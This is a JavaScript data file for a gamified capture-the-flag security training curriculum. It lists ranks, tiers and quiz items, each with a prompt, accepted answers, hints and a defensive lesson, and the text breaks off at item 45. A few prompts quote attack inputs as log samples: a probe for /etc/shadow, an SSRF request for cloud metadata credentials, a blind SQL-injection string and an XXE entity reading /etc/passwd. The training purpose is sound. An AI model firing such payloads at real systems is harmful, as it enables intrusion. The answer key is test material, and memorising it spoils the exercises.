/* ============================================================================
 * FuturisticSoftwares — TerminalDeck 200-Challenge BIG ARENA CTF & Bug Bounty Curriculum
 * Auto-generated & mathematically verified by scripts/generate-ctf-100.mjs
 * Total: 210 Challenges (Easy: 55, Normal: 63, Hard: 51, Elite: 41) | 56450 Total XP
 * Includes 5 Original Virtual Cyber-Range Boxes, 50 Bug-Bounty Triage Cases & Crypto/Codec Lab.
 * 100% Ethical, Plagiarism-Free, Defensive — Zero backend/admin disclosure.
 * ============================================================================ */
(function initCtfCurriculum100(global) {
  'use strict';
  global.FS_CTF_CURRICULUM_100 = {
  "version": "5.0.0",
  "totalQuests": 210,
  "totalXp": 56450,
  "tierCounts": {
    "easy": 55,
    "normal": 63,
    "hard": 51,
    "elite": 41
  },
  "tiers": {
    "easy": {
      "label": "EASY",
      "xp": 100,
      "reqRank": 0,
      "range": "55 Tasks"
    },
    "normal": {
      "label": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "range": "63 Tasks"
    },
    "hard": {
      "label": "HARD",
      "xp": 350,
      "reqRank": 4,
      "range": "51 Tasks"
    },
    "elite": {
      "label": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "range": "41 Tasks"
    }
  },
  "ranks": [
    {
      "rank": 0,
      "title": "RANK 0 // SECURITY TRAINEE",
      "minSolved": 0,
      "minXp": 0,
      "reqEasy": 0,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 1: EASY Tier (55 tasks incl. Lab VPN Setup) + 35+ Crypto/Codec Tools + lab-vault-01"
    },
    {
      "rank": 1,
      "title": "RANK 1 // TIER-1 SOC ANALYST",
      "minSolved": 20,
      "minXp": 2000,
      "reqEasy": 20,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "SOC Analyst Badge + 14-File Sandbox Evidence Lab + Lab VPN Tunnel Ready"
    },
    {
      "rank": 2,
      "title": "RANK 2 // CYBER FOUNDATIONS SPECIALIST",
      "minSolved": 55,
      "minXp": 5500,
      "reqEasy": 55,
      "reqNormal": 0,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 2 UNLOCKED: NORMAL Tier (63 tasks) + 12 VPN Cyber-Range VMs + 50 Bug Bounty Cases"
    },
    {
      "rank": 3,
      "title": "RANK 3 // NETWORK & WEB DEFENDER (MIRAGE)",
      "minSolved": 86,
      "minXp": 11700,
      "reqEasy": 55,
      "reqNormal": 31,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "SECTOR MIRAGE (V-Display, VPN/WG Lab Hub, CyberRange Lab v1.0, CyberBrowser v4.0, World Preview)"
    },
    {
      "rank": 4,
      "title": "RANK 4 // BLUE-TEAM SECURITY ENGINEER",
      "minSolved": 118,
      "minXp": 18100,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 0,
      "reqElite": 0,
      "unlock": "PHASE 3 UNLOCKED: HARD Tier (51 tasks) + Cloud/K8s/DB/Bounty Virtual Lab VMs"
    },
    {
      "rank": 5,
      "title": "RANK 5 // DFIR INCIDENT RESPONDER",
      "minSolved": 143,
      "minXp": 26850,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 25,
      "reqElite": 0,
      "unlock": "DFIR Forensics & Cloud Hardening Seal"
    },
    {
      "rank": 6,
      "title": "RANK 6 // SENIOR THREAT HUNTER",
      "minSolved": 169,
      "minXp": 35950,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 51,
      "reqElite": 0,
      "unlock": "PHASE 4 UNLOCKED: ELITE Tier (41 tasks) + SOC/Crypto/Zero-Trust Virtual Lab VMs"
    },
    {
      "rank": 7,
      "title": "RANK 7 // ADVERSARY EMULATION SPECIALIST",
      "minSolved": 182,
      "minXp": 42450,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 51,
      "reqElite": 13,
      "unlock": "Red/Blue Adversary Defense Seal"
    },
    {
      "rank": 8,
      "title": "RANK 8 // PRINCIPAL SECURITY ARCHITECT",
      "minSolved": 196,
      "minXp": 49450,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 51,
      "reqElite": 27,
      "unlock": "Zero-Trust Enterprise Architect Seal"
    },
    {
      "rank": 9,
      "title": "RANK 9 // CISO GRANDMASTER WHITE-HAT",
      "minSolved": 210,
      "minXp": 56450,
      "reqEasy": 55,
      "reqNormal": 63,
      "reqHard": 51,
      "reqElite": 41,
      "unlock": "ALL 210/210 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!"
    }
  ],
  "quests": [
    {
      "num": 1,
      "id": "CTF-001",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Intercepted Base64 Auth Header",
      "prompt": "SOC Alert -> Suspicious HTTP header captured: \"X-Trace-Token: RlN7U0lHTkFMX0JSRUFDSH0=\". Decode this Base64 token and submit the flag.",
      "answers": [
        "fs{signal_breach}",
        "signal_breach"
      ],
      "hint": "Use built-in command: b64dec <token>",
      "toolHint": "b64dec",
      "lesson": "Base64 is encoding, never encryption. Always inspect encoded headers during HTTP log triage."
    },
    {
      "num": 2,
      "id": "CTF-002",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Hex-Encoded C2 Beacon Tag",
      "prompt": "Firewall log captured hex payload: \"5a45524f5f5452555354\". Convert the hexadecimal bytes to ASCII text.",
      "answers": [
        "zero_trust",
        "fs{zero_trust}"
      ],
      "hint": "Run built-in tool: hex2txt <hex>",
      "toolHint": "hex2txt",
      "lesson": "Attackers frequently hex-encode short beacon markers to bypass naive ASCII string rules."
    },
    {
      "num": 3,
      "id": "CTF-003",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Web & OWASP",
      "title": "URL-Encoded Directory Probe",
      "prompt": "Nginx access log shows encoded probe: \"%65%74%63%2F%73%68%61%64%6F%77\". Decode the percent-encoded string.",
      "answers": [
        "etc/shadow",
        "/etc/shadow"
      ],
      "hint": "Use built-in command: urldec <string>",
      "toolHint": "urldec",
      "lesson": "WAF bypass attempts often percent-encode slashes and filenames; normalize logs before matching signatures."
    },
    {
      "num": 4,
      "id": "CTF-004",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "ROT13 Phishing Dropper Note",
      "prompt": "Analyst recovered obfuscated script note: \"QRSRAQ_YVAHK\". Decode this ROT13 string.",
      "answers": [
        "defend_linux",
        "fs{defend_linux}"
      ],
      "hint": "Run built-in command: rot13 <text>",
      "toolHint": "rot13",
      "lesson": "ROT13 shifts each Latin letter by 13 places; applying it twice restores the original plaintext."
    },
    {
      "num": 5,
      "id": "CTF-005",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "Encrypted SSH Default Port",
      "prompt": "Your hardening playbook blocks unused TCP ports on a new Debian server. What is the standard IANA TCP port number for SSH?",
      "answers": [
        "22",
        "tcp/22",
        "port 22"
      ],
      "hint": "Standard Secure Shell remote administration port.",
      "toolHint": "status",
      "lesson": "Always move or firewall TCP/22 with key-only Ed25519 authentication and fail2ban rate limiting."
    },
    {
      "num": 6,
      "id": "CTF-006",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "WireGuard VPN UDP Port",
      "prompt": "You are configuring a strict ufw egress policy for WireGuard VPN tunnels. What is WireGuard's standard default UDP listening port?",
      "answers": [
        "51820",
        "udp/51820",
        "port 51820"
      ],
      "hint": "Five-digit port in the 51xxx range used by WireGuard.",
      "toolHint": "status",
      "lesson": "WireGuard operates silently over UDP/51820 and drops unauthenticated packets without replying."
    },
    {
      "num": 7,
      "id": "CTF-007",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Web & OWASP",
      "title": "Force HTTPS Transport Header",
      "prompt": "Which 4-letter HTTP response header acronym instructs browsers to connect strictly over HTTPS and prevents SSL-stripping downgrades?",
      "answers": [
        "hsts",
        "strict-transport-security"
      ],
      "hint": "Short for HTTP Strict Transport Security.",
      "toolHint": "status",
      "lesson": "HSTS with includeSubDomains and preload stops man-in-the-middle HTTP downgrade attacks automatically."
    },
    {
      "num": 8,
      "id": "CTF-008",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Web & OWASP",
      "title": "Script Injection Defense Header",
      "prompt": "Which 3-letter HTTP security header restricts allowed JavaScript origins (e.g., script-src 'self') to stop Cross-Site Scripting (XSS)?",
      "answers": [
        "csp",
        "content-security-policy"
      ],
      "hint": "Short for Content Security Policy.",
      "toolHint": "status",
      "lesson": "A strict CSP without unsafe-inline blocks injected XSS payloads even if a template bug exists."
    },
    {
      "num": 9,
      "id": "CTF-009",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Linux & Kernel",
      "title": "Private SSH Key Octal Mode",
      "prompt": "OpenSSH refuses to use ~/.ssh/id_ed25519 if group or world users can read it. What 3-digit chmod octal gives owner read+write only (rw-------)?",
      "answers": [
        "600",
        "0600"
      ],
      "hint": "Test with built-in tool: chmod 600",
      "toolHint": "chmod",
      "lesson": "Owner read(4)+write(2)=6 and zero permissions for group/others protects private keys on multi-user hosts."
    },
    {
      "num": 10,
      "id": "CTF-010",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Linux & Kernel",
      "title": "Executable Script Octal Mode",
      "prompt": "What 3-digit chmod octal grants owner full rwx and group/others read+execute (rwxr-xr-x) for a standard Linux CLI script?",
      "answers": [
        "755",
        "0755"
      ],
      "hint": "Test with built-in tool: chmod 755",
      "toolHint": "chmod",
      "lesson": "755 prevents non-root users from tampering with shared executables while allowing normal execution."
    },
    {
      "num": 11,
      "id": "CTF-011",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Binary Telemetry Recovery",
      "prompt": "Sensor dump emitted 8-bit ASCII binary: \"01010011 01001111 01000011 00110010 00110100\". Convert this binary stream to text.",
      "answers": [
        "soc24"
      ],
      "hint": "Use built-in tool: bin2txt <bits>",
      "toolHint": "bin2txt",
      "lesson": "Binary dumps appear in raw protocol captures and embedded firmware diagnostics."
    },
    {
      "num": 12,
      "id": "CTF-012",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Atbash Mirror Cipher",
      "prompt": "Incident note uses A<->Z mirror substitution: \"URIVDZOO\". Decrypt the Atbash cipher.",
      "answers": [
        "firewall"
      ],
      "hint": "Run built-in command: atbash <text>",
      "toolHint": "atbash",
      "lesson": "Atbash maps A->Z, B->Y, C->X; recognizing monoalphabetic ciphers speeds up CTF and obfuscation triage."
    },
    {
      "num": 13,
      "id": "CTF-013",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "DNS Standard Port",
      "prompt": "To enforce DNS-over-HTTPS (DoH) and stop plain DNS leaks, you block legacy unencrypted DNS egress. Which UDP/TCP port handles classic DNS?",
      "answers": [
        "53",
        "udp/53",
        "tcp/53",
        "port 53"
      ],
      "hint": "Classic Domain Name System lookup port under 100.",
      "toolHint": "status",
      "lesson": "Blocking outbound UDP/53 forces endpoints to use encrypted DNS-over-HTTPS (443) or DNS-over-TLS (853)."
    },
    {
      "num": 14,
      "id": "CTF-014",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "HTTPS TLS Default Port",
      "prompt": "What standard TCP port carries encrypted HTTPS web traffic and DNS-over-HTTPS (DoH)?",
      "answers": [
        "443",
        "tcp/443",
        "port 443"
      ],
      "hint": "Standard TLS web port.",
      "toolHint": "status",
      "lesson": "Always inspect TLS SNI and JA3/JA4 fingerprints on TCP/443 because malware frequently blends into HTTPS."
    },
    {
      "num": 15,
      "id": "CTF-015",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Web & OWASP",
      "title": "Prevent Clickjacking Framing",
      "prompt": "Which legacy HTTP header (or CSP directive frame-ancestors) stops attackers from embedding your login page inside an invisible iframe? Give the header name or 3-letter shorthand (XFO).",
      "answers": [
        "x-frame-options",
        "xfo",
        "frame-ancestors"
      ],
      "hint": "Starts with X-Frame-... (or 3 letters XFO).",
      "toolHint": "status",
      "lesson": "Clickjacking tricks users into clicking hidden UI buttons; set frame-ancestors 'none' or X-Frame-Options: DENY."
    },
    {
      "num": 16,
      "id": "CTF-016",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Email & Phishing",
      "title": "Sender IP Authorization Record",
      "prompt": "Which 3-letter DNS TXT record standard lists authorized mail server IPs allowed to send email for your domain?",
      "answers": [
        "spf",
        "sender policy framework"
      ],
      "hint": "Short for Sender Policy Framework.",
      "toolHint": "status",
      "lesson": "SPF + DKIM + DMARC with p=reject stops spoofed phishing emails impersonating your domain."
    },
    {
      "num": 17,
      "id": "CTF-017",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Email & Phishing",
      "title": "Cryptographic Email Signing",
      "prompt": "Which 4-letter email authentication protocol attaches a cryptographic RSA/Ed25519 signature header to verify messages were not altered in transit?",
      "answers": [
        "dkim",
        "domainkeys identified mail"
      ],
      "hint": "4-letter acronym paired with SPF and DMARC.",
      "toolHint": "status",
      "lesson": "DKIM binds the email body and headers to the sending domain's public DNS key."
    },
    {
      "num": 18,
      "id": "CTF-018",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Email & Phishing",
      "title": "Domain Spoofing Enforcement Policy",
      "prompt": "Which 5-letter DNS policy framework unifies SPF and DKIM alignment and tells receivers to quarantine or reject spoofed mail?",
      "answers": [
        "dmarc"
      ],
      "hint": "Published at _dmarc.yourdomain.com.",
      "toolHint": "status",
      "lesson": "Publishing v=DMARC1; p=reject; prevents brand impersonation across global mail providers."
    },
    {
      "num": 19,
      "id": "CTF-019",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "SHA-256 Digest Hex Length",
      "prompt": "You verify a CyberDeckOS release archive using sha256sum. How many hexadecimal characters are in a complete SHA-256 hash?",
      "answers": [
        "64",
        "64 chars",
        "64 hex"
      ],
      "hint": "256 bits divided by 4 bits per hex digit.",
      "toolHint": "hash",
      "lesson": "You can test this directly with \"hash test\" — SHA-256 always produces 64 hex characters (32 bytes)."
    },
    {
      "num": 20,
      "id": "CTF-020",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Reversed Log Indicator",
      "prompt": "Suspicious script hides a domain backwards: \"ved.kcedrebyc.eruces\". Reverse the string to reveal the hostname.",
      "answers": [
        "secure.cyberdeck.dev"
      ],
      "hint": "Use built-in command: rev <text>",
      "toolHint": "rev",
      "lesson": "Simple string reversal is commonly used in PowerShell and bash droppers to evade static IOC greps."
    },
    {
      "num": 21,
      "id": "CTF-021",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "SMB Lateral Movement Port",
      "prompt": "Ransomware operators love scanning LANs for exposed Windows File Sharing (SMB). Which TCP port does modern direct SMB use?",
      "answers": [
        "445",
        "tcp/445",
        "port 445"
      ],
      "hint": "TCP port in the 440s targeted by EternalBlue and ransomware.",
      "toolHint": "status",
      "lesson": "Never expose TCP/445 to the public internet and segment SMB internally behind strict firewall rules."
    },
    {
      "num": 22,
      "id": "CTF-022",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Network Forensics",
      "title": "RDP Brute-Force Port",
      "prompt": "Automated botnets constantly brute-force exposed Windows Remote Desktop Protocol servers. What is RDP's default TCP port?",
      "answers": [
        "3389",
        "tcp/3389",
        "port 3389"
      ],
      "hint": "Four-digit port starting with 33..",
      "toolHint": "status",
      "lesson": "Always place RDP behind a WireGuard VPN or Zero-Trust tunnel — never expose TCP/3389 publicly."
    },
    {
      "num": 23,
      "id": "CTF-023",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Web & OWASP",
      "title": "Cookie JavaScript Protection Flag",
      "prompt": "Which cookie attribute blocks document.cookie JavaScript access so an XSS bug cannot steal a user's session cookie?",
      "answers": [
        "httponly",
        "http-only"
      ],
      "hint": "Two words combined: Http + Only.",
      "toolHint": "status",
      "lesson": "Always pair HttpOnly, Secure, and SameSite=Strict/Lax on every authentication cookie."
    },
    {
      "num": 24,
      "id": "CTF-024",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "SOC & Crypto",
      "title": "Caesar Shift +5 Recovery",
      "prompt": "SOC intercepted shifted alert label: \"GQZJ_YJFR\". Shift backwards by 5 (or +21) to recover the original phrase.",
      "answers": [
        "blue_team"
      ],
      "hint": "Run: caesar -5 <text>",
      "toolHint": "caesar",
      "lesson": "Caesar shifts preserve letter frequency and can be solved immediately by testing all 25 rotations."
    },
    {
      "num": 25,
      "id": "CTF-025",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "DFIR & Logs",
      "title": "Virtual Lab Briefing Check",
      "prompt": "Inspect the sandboxed file \"signal_01.hex\" using \"cat signal_01.hex\", unwrap Hex -> Base64 using \"hex2txt\" then \"b64dec\", and submit the recovered flag.",
      "answers": [
        "fs{signal_breach}",
        "signal_breach"
      ],
      "hint": "Chain: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>",
      "toolHint": "cat",
      "lesson": "Chained encoding (Hex wrapping Base64) is a classic real-world log & payload obfuscation pattern."
    },
    {
      "num": 26,
      "id": "CTF-026",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "CIDR Broadcast Ceiling (/26)",
      "prompt": "WAF Alert -> Rogue scanner originated inside subnet 192.168.40.64/26 (see \"cat waf_alert.log\"). Compute the exact IPv4 broadcast address of this subnet.",
      "answers": [
        "192.168.40.127"
      ],
      "hint": "Run built-in tool: cidr 192.168.40.64/26",
      "toolHint": "cidr",
      "lesson": "Accurate CIDR boundary calculation prevents accidentally blocking legitimate neighboring subnets in firewall rules."
    },
    {
      "num": 27,
      "id": "CTF-027",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Usable Hosts in a /28 DMZ",
      "prompt": "Your architect provisions a compact 10.20.30.16/28 DMZ segment. How many usable IPv4 host addresses fit inside a /28 subnet?",
      "answers": [
        "14",
        "14 hosts"
      ],
      "hint": "Run: cidr 10.20.30.16/28",
      "toolHint": "cidr",
      "lesson": "A /28 has 16 total addresses minus 1 network address and 1 broadcast address = 14 usable hosts."
    },
    {
      "num": 28,
      "id": "CTF-028",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Network Base Address (/25)",
      "prompt": "An intrusion alert cites host 172.16.88.200 inside a /25 VLAN. What is the exact network base address of that /25 subnet?",
      "answers": [
        "172.16.88.128"
      ],
      "hint": "Run: cidr 172.16.88.200/25",
      "toolHint": "cidr",
      "lesson": "Knowing which half of a /24 an IP sits in lets incident responders isolate the exact VLAN rapidly."
    },
    {
      "num": 29,
      "id": "CTF-029",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "SOC & Crypto",
      "title": "Chained Hex -> Base64 Payload",
      "prompt": "Proxy log captured double-wrapped beacon: \"526c4e3751306842535535665130784651564a39\". Unwrap Hex first, then Base64.",
      "answers": [
        "fs{chain_clear}",
        "chain_clear"
      ],
      "hint": "First hex2txt <payload>, then b64dec <result>.",
      "toolHint": "hex2txt",
      "lesson": "Multi-stage decoders are everyday work for SOC analysts triaging encoded HTTP and PowerShell commands."
    },
    {
      "num": 30,
      "id": "CTF-030",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "SOC & Crypto",
      "title": "Chained URL -> Base64 Token",
      "prompt": "Captured query parameter: \"?s=%55%45%46%44%53%30%56%55%58%30%64%56%51%56%4A%45\". Run urldec then b64dec to extract the plaintext.",
      "answers": [
        "packet_guard"
      ],
      "hint": "Chain: urldec <val> -> b64dec <val>",
      "toolHint": "urldec",
      "lesson": "Always decode transport layers (URL) before content layers (Base64) during web log forensics."
    },
    {
      "num": 31,
      "id": "CTF-031",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Cloud Metadata SSRF Class",
      "prompt": "WAF Alert -> GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ — Name this 4-letter OWASP vulnerability class.",
      "answers": [
        "ssrf",
        "server-side request forgery"
      ],
      "hint": "Forcing a target server to fetch internal or cloud metadata URLs.",
      "toolHint": "status",
      "lesson": "Block private/link-local IPs (169.254.0.0/16, 127.0.0.0/8, 10.0.0.0/8) and require IMDSv2 on cloud instances."
    },
    {
      "num": 32,
      "id": "CTF-032",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Wildcard Credentials Header Flaw",
      "prompt": "Header Audit -> API echoes \"Access-Control-Allow-Origin: https://untrusted.test\" paired with \"Access-Control-Allow-Credentials: true\". Name this 4-letter web security mechanism.",
      "answers": [
        "cors",
        "cross-origin resource sharing"
      ],
      "hint": "4-letter browser cross-origin policy acronym.",
      "toolHint": "status",
      "lesson": "Never dynamically reflect arbitrary Origin headers alongside Access-Control-Allow-Credentials: true."
    },
    {
      "num": 33,
      "id": "CTF-033",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "JWT Claim Inspection",
      "prompt": "Inspect this intercepted JWT using \"jwtdec\": \"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmFseXN0Iiwic2NvcGUiOiJhdWRpdCIsImZsYWciOiJKV1RfVkVSSUZJRUQifQ.sig\". What is the value of the \"flag\" claim?",
      "answers": [
        "jwt_verified"
      ],
      "hint": "Run built-in tool: jwtdec <token>",
      "toolHint": "jwtdec",
      "lesson": "JWT payloads are only Base64URL encoded — never store secrets inside JWT claims and always verify signatures server-side."
    },
    {
      "num": 34,
      "id": "CTF-034",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "JWT Algorithm None Pitfall",
      "prompt": "Legacy JWT libraries once accepted unsigned tokens when the header field \"alg\" was modified to what 4-letter value?",
      "answers": [
        "none",
        "\"none\"",
        "alg none"
      ],
      "hint": "Literally the word meaning zero algorithm.",
      "toolHint": "jwtdec",
      "lesson": "Always pin an explicit allowlist of cryptographic algorithms (e.g., EdDSA or RS256) in your JWT verifier."
    },
    {
      "num": 35,
      "id": "CTF-035",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Direct Object Reference Flaw",
      "prompt": "API Audit -> Changing /api/invoices/1042 to /api/invoices/1043 returns another customer's receipt because ownership was not checked. Name this 4-letter vulnerability.",
      "answers": [
        "idor",
        "bola",
        "insecure direct object reference"
      ],
      "hint": "4-letter acronym (OWASP API1 / BOLA or classic IDOR).",
      "toolHint": "status",
      "lesson": "Enforce server-side object ownership checks on every single record fetch, update, and delete."
    },
    {
      "num": 36,
      "id": "CTF-036",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Time-Based Blind SQLi Detection",
      "prompt": "Access Log -> GET /search?q=1%27+AND+SLEEP(5)--+- caused consistent 5012ms latency spikes. Name this specific 4-letter injection class.",
      "answers": [
        "sqli",
        "sql injection",
        "blind sqli"
      ],
      "hint": "Abbreviation for SQL Injection.",
      "toolHint": "status",
      "lesson": "Parameterized prepared statements separate SQL syntax from user values, stopping SQLi completely."
    },
    {
      "num": 37,
      "id": "CTF-037",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Cross-Site Request Forgery Defense",
      "prompt": "Which 4-letter web attack abuses a victim's ambient session cookies from a third-party site, mitigated via SameSite cookies and synchronizer tokens?",
      "answers": [
        "csrf",
        "xsrf",
        "cross-site request forgery"
      ],
      "hint": "4-letter acronym defended by SameSite=Strict and anti-forgery tokens.",
      "toolHint": "status",
      "lesson": "Combine SameSite=Lax/Strict cookies with per-session cryptographic tokens on all state-changing POST routes."
    },
    {
      "num": 38,
      "id": "CTF-038",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "XML External Entity Exposure",
      "prompt": "An upload parser processes SVG/DOCX XML with <!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>. Name this 3-letter vulnerability.",
      "answers": [
        "xxe",
        "xml external entity"
      ],
      "hint": "3-letter acronym for XML External Entity.",
      "toolHint": "status",
      "lesson": "Disable DTD processing and external entity resolution in every XML parser across your backend stack."
    },
    {
      "num": 39,
      "id": "CTF-039",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Stealth TCP Xmas Scan Flags",
      "prompt": "IDS alert shows TCP packets arriving with FIN + PSH + URG flags lit simultaneously to probe closed ports. What festive 4-letter name identifies this Nmap scan?",
      "answers": [
        "xmas",
        "xmas scan",
        "christmas"
      ],
      "hint": "Named because the packet flags are \"lit up like a tree\".",
      "toolHint": "status",
      "lesson": "Stateful firewalls drop anomalous flag combinations like FIN+PSH+URG immediately before reaching hosts."
    },
    {
      "num": 40,
      "id": "CTF-040",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Half-Open SYN Scan Technique",
      "prompt": "Firewall logs show rapid TCP SYN packets to 1,000 ports followed immediately by RST without completing the 3-way handshake. What 3-letter scan type is this?",
      "answers": [
        "syn",
        "syn scan",
        "half-open"
      ],
      "hint": "Named after the first TCP handshake flag (Nmap -sS).",
      "toolHint": "status",
      "lesson": "TCP SYN flood protection (tcp_syncookies=1) and port-scan rate limits neutralize reconnaissance bursts."
    },
    {
      "num": 41,
      "id": "CTF-041",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Layer-2 MITM Protocol Abuse",
      "prompt": "LAN sensor reports two different MAC addresses claiming the default gateway IPv4 address 192.168.1.1 every 2 seconds. Name the 3-letter protocol being spoofed.",
      "answers": [
        "arp",
        "arp spoofing",
        "arp poisoning"
      ],
      "hint": "Address Resolution Protocol at Layer 2.",
      "toolHint": "status",
      "lesson": "Enable Dynamic ARP Inspection (DAI) on managed switches and enforce end-to-end TLS/VPN encryption."
    },
    {
      "num": 42,
      "id": "CTF-042",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "DNS Zone Transfer Audit",
      "prompt": "Recon log shows an external host requesting a full copy of every internal subdomain from a misconfigured nameserver. Name this 4-letter DNS query type.",
      "answers": [
        "axfr",
        "zone transfer"
      ],
      "hint": "Four letters starting with AX.. (dig axfr).",
      "toolHint": "status",
      "lesson": "Restrict AXFR zone transfers strictly to authorized secondary nameserver IPs authenticated with TSIG keys."
    },
    {
      "num": 43,
      "id": "CTF-043",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Tor Local SOCKS5 Port",
      "prompt": "You are configuring ProxyChains-NG to route OSINT lookups cleanly through the local Tor daemon. What is Tor's default localhost SOCKS5 port?",
      "answers": [
        "9050",
        "127.0.0.1:9050",
        "port 9050"
      ],
      "hint": "Four-digit port starting with 90.. used by the Tor service.",
      "toolHint": "status",
      "lesson": "Always enable proxy_dns in proxychains.conf so DNS lookups route through the tunnel instead of leaking to your ISP."
    },
    {
      "num": 44,
      "id": "CTF-044",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cloud & IAM",
      "title": "AWS S3 Public Exposure Term",
      "prompt": "Cloud posture scanner flags a storage bucket readable by \"http://acs.amazonaws.com/groups/global/AllUsers\". What 3-letter access mechanism was misconfigured?",
      "answers": [
        "acl",
        "s3 acl",
        "bucket acl"
      ],
      "hint": "Short for Access Control List.",
      "toolHint": "status",
      "lesson": "Enable Account-Level Block Public Access and disable legacy S3 ACLs in favor of strict least-privilege IAM policies."
    },
    {
      "num": 45,
      "id": "CTF-045",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cloud & IAM",
      "title": "Least Privilege Principle Acronym",
